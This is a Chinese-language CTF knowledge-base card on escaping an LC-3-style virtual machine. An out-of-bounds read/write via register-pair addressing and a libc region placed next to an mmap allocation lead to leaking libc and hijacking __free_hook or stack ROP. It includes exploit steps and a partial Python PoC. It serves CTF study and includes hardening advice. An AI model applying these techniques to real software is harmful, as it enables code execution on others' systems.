---
id: ctf-pwn-lc3-vm-escape-register-pair-oob-mmap-libc-adjacent
title: LC-3 风格 VM 逃逸：OP_LDR/OP_STR 用两个 16 位寄存器拼 32 位地址越界读写，malloc(0x20000) 经 mmap 紧贴 libc 固定偏移，读 libc 后 __free_hook=system 或 environ 栈 ROP
type: scenario
domain: ctf
path: ctf/pwn
technique: lc3-vm-register-pair-oob-mmap-libc-adjacent-escape
tags:
- ctf
- pwn
- vm-escape
- lc3
- oob-rw
- mmap
- libc
- free-hook
- environ
- rop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1291
  verified_at: '2026-12-15T06:03:45+08:00'
  notes: 已对照原文全文（无图片）核对：OP_LDR/OP_STR 改为 addr=(reg[r1]<<16)+reg[r2] 越界读写、mem_read/mem_write 仅 address<0 检查、init 中 malloc(sizeof(uint16_t)*UINT16_MAX) 大块 32 位 mmap 紧贴 libc（vmmap 0xf7df2000-0xf7e14000 与 libc 0xf7e14000 相差 0x22000）、读 _IO_2_1_stdin_ 泄 libc、__free_hook=system 与 environ 栈 ROP 两条链、calculate_off 用 2^32 回绕绕过负偏移检查、LC-3 大端 convert_addr/swap 均与原文及 exp 一致；32 位 onegadget 条件不满足的说法与原文一致；非组件类无 affected_versions（已 clear）。
url: /docs/ctf/pwn/ctf-pwn-lc3-vm-escape-register-pair-oob-mmap-libc-adjacent/
draft: false
kb_aliases:
- LC-3 VM escape
- VM 逃逸 reg 拼 32 位地址
- OP_LDR OP_STR 越界读写
- 32 位 mmap 大块紧邻 libc
- memory 固定偏移 libc
- 虚拟机 pwn 逃逸
---

## 一句话结论

32 位 LC-3 风格 VM 题：`OP_LDR`/`OP_STR` 被改成 `int32_t addr = (reg[r1] << 16) + reg[r2]`（两个 16 位寄存器拼 32 位地址）且不做范围校验，直接成为越界读写原语；`memory = malloc(sizeof(uint16_t) * UINT16_MAX)`（≈0x20000）这种大分配在 32 位 glibc 2.23 下走 mmap，恰好落在 libc 段正下方且距离固定（本例 0x22000，ASLR 只整体平移），于是固定偏移即可读写 libc：读 `_IO_2_1_stdin_` 指针算出 libc 基址（或经地址 ×2 回绕读 GOT 的 printf），随后把 `__free_hook` 改成 `system` 并往 memory 写 "/bin/sh"，EXIT 时 `cleanup()` 的 `free(memory)` 触发 `system("/bin/sh")`；也可读 environ 泄栈后写栈上返回地址做 ROP。

## 原理

- **VM 结构**：仿 LC-3（16 位寄存器、16 位指令字（大端）、`uint16_t *memory` 内存数组），`init()` 里 `memory = (uint16_t*)malloc(sizeof(uint16_t) * UINT16_MAX); reg = (uint16_t*)malloc(sizeof(uint16_t) * R_COUNT);`，题目编译为 32 位 binary、保护全开。
- **漏洞（两条指令同一改法）**：`OP_LDR` 中 `r0=(instr>>9)&7; r1=(instr>>6)&7; r2=(instr>>3)&7; int32_t addr = (reg[r1] << 16) + reg[r2]; reg[r0] = mem_read(addr);`，`OP_STR` 中 `int32_t addr = (reg[r1] << 16) + reg[r2]; mem_write(addr, reg[r0]);`——原 LC-3 只有 16 位寻址，这里用两个 16 位寄存器拼出任意 32 位地址，而 `mem_read/mem_write` 只做 `if (address < 0) exit(0);` 的负值检查，没有上界 → 对 memory 之外的 32 位地址越界读写。
- **负偏移的绕法**：`address < 0` 只挡负 int32。要访问比 memory 低的地址（如 GOT），把 `(dst - memory)` 先 `+ 0x100000000` 再 `/2` 得到一个大的正 32 位 offset（exp 的 `calculate_off`），VM 里 `memory[address]` 的 `address*2` 在 32 位指针算术中回绕，正好落回目标地址。
- **关键布局（32 位大 malloc）**：vmmap 显示 `memory`（0xf7df2000-0xf7e14000，0x22000）紧挨着 libc（0xf7e14000 起）——32 位 glibc 2.23 对超过 mmap 阈值的大块用 mmap，自顶向下分配，固定落在 libc 下方；因为 libc 与 memory 的相对距离不随 ASLR 变化，固定偏移越界即可定向读写 libc（`libc_base = memory + 0x22000`）。
- **利用链 A（solver 做法）**：读 libc 中 `_IO_2_1_stdin_` 指针（libc+0x1b2e00）→ libc base → memory = libc - 0x22000；`write_primitive(__free_hook, system)`，把 "/bin/sh" 写进 memory，发 EXIT → `cleanup(){ free(memory); free(reg); }` 的 `free(memory)` 落入 `__free_hook` → `system("/bin/sh")`。
- **利用链 B（作者 exp）**：`read_primitive(calculate_off(elf.got['printf']))` 读 GOT 泄 libc → 读 libc `environ` 泄栈指针 → `write_primitive(environ-0xa0, system)` 与 `(".../bin/sh" 地址)` 写返回地址成 ROP → EXIT。
- **32 位 one_gadget 难用**：原文指出 32 位下把 `__malloc_hook/__free_hook` 写 onegadget 时栈上条件怎么调都不满足（无法找到 null 表项）→ 改用 `__free_hook=system` 或（禁 execve 时）setcontext 路线（见关联卡）。
- **LC-3 大端**：payload 里 32 位地址/值要拆成两个大端 16 位字（`convert_addr(addr) = p16(addr & 0xffff) + p16(addr >> 16)`），写 ROP/shellcode 时 32 位字还需字节 swap。
- **VM 原语写法**：用 LC-3 字节码（`LD` 把地址高低半字载入寄存器对 → `LDR/STR` 读写 → `OUT` 输出 → `HALT`）自造 `read_primitive/write_primitive`。

## 触发条件

- 32 位 ELF（i386）+ glibc 2.23；VM 访存指令可拼出 32 位地址且不验上界（本题 OP_LDR/OP_STR）。
- `memory` 用大 malloc（≈0x20000）分配，走 mmap 落到 libc 正下方（同 libc/内核下偏移固定，可本地量）。
- 能向 VM 输入任意字节码（程序）；有输出指令（OUT）便于回显泄漏；退出路径有 `free(memory)`（cleanup）。
- 已知（或可读 GOT 推出）libc 版本。

## 利用步骤

1. 逆向 VM 指令集：定位读写内存的 OP_LDR/OP_STR（`addr = (reg[r1]<<16)+reg[r2]`）、OUT/HALT/EXIT，确认无边界检查。
2. 用 LD 装载地址高低 16 位 + LDR/STR 读写 + OUT 打印，写 read_primitive / write_primitive 两个 LC-3 小程序（注意大端 p16 编码）。
3. vmmap 量出 memory→libc 固定偏移（0x22000）；`read_primitive` 读 `libc+0x1b2e00`（_IO_2_1_stdin_）得 libc 指针 → libc base → memory = libc - 0x22000。
4. 链 A：write_primitive 把 `__free_hook` 为 `system`；把 "/bin/sh" 写入 memory；do_exit（EXIT 指令）→ cleanup 里 `free(memory)` 命中 `__free_hook`。
5. 链 B：读 `environ` 得栈地址；write_primitive 在 `environ-0xa0` 处写 `system` 与 "/bin/sh" 指针；EXIT。
6. 禁 execve 场景改走 32 位 setcontext（`__free_hook=setcontext+39` + fake ucontext + mprotect ROP + shellcode，见关联卡）。

## PoC

关键片段（原文 exp）：

```python
def calculate_off(dst):
    off = dst - memory
    return off / 2 + 0x100000000 if off < 0 else off / 2   # 负偏移用 2^32 回绕

def read_primitive(addr):
    with context.local(endian='big'):
        code  = p16(0x3000)               # .ORIG 0x3000
        code += p16(0x2407)               # LD R2, X
        code += p16(0x2207)               # LD R1, Y
        code += p16(0x608a)               # LDR R0, R2, #10  -> OOB read
        code += p16(0xF021)               # OUT
        code += p16(0x1261)               # ADD R1, R1, #1
        code += p16(0x608A)               # LDR R0, R2, #10
        code += p16(0xF021)               # OUT
        code += p16(0xF025)               # HALT
        code += p16(addr >> 16) + p16(addr & 0xFFFF)
    return code

# leak __IO_2_1_stdin_ by fixed offset from memory
off = (-8 + 0x22000 + libc.symbols['_IO_2_1_stdin_'] - libc.address) / 2
libc.address = u32(leak) - libc.symbols['_IO_2_1_stdin_']
off = (-8 + 0x22000 + libc.symbols['__free_hook'] - libc.address) / 2
# write_primitive(off, system); write "/bin/sh" into memory; EXIT -> cleanup free(memory)
```

## 变体与关联

- 关联：[[binary-pwn-i386-setcontext-freehook-pivot-mprotect-shellcode]]（禁 execve 时的 32 位 setcontext 路线）、[[ctf-pwn-vmpwn-easyvm-oob-write-malloc-hook-onegadget]]、[[ctf-pwn-custom-vm-opcode-native-memory-got-restart-onegadget]]、[[ctf-pwn-custom-risc-vm-offset-width-mismatch-oob-rw]]、[[ctf-pwn-vm-heap-uaf-largebin-environ-stack-rop]]。
- 关联（大块 mmap 紧邻 libc 的固定偏移）：[[binary-pwn-heap-mmap-near-libc-size-snapshot-stdout-leak-exit-hook]]、[[binary-pwn-heap-blindless-brainfuck-relative-write-exit-hook-bruteforce]]。
- 变体：`__free_hook=system` + 内存写 "/bin/sh"；environ 栈 ROP；32 位 setcontext pivot。
- 边界：32 位专用；mmap 紧邻 libc 的偏移依赖同版本 libc/内核，本地量；`address<0` 检查用 2^32 回绕绕过。

## 检测与防御

- 防御（出题/加固）：VM 访存指令必须做真实边界检查（地址 < 内存长度）；不要把两个 16 位寄存器无校验拼成 32 位地址；`mem_read/mem_write` 的 `address<0` 不是边界检查；避免让控制数据紧邻 libc。
- 检测：无。
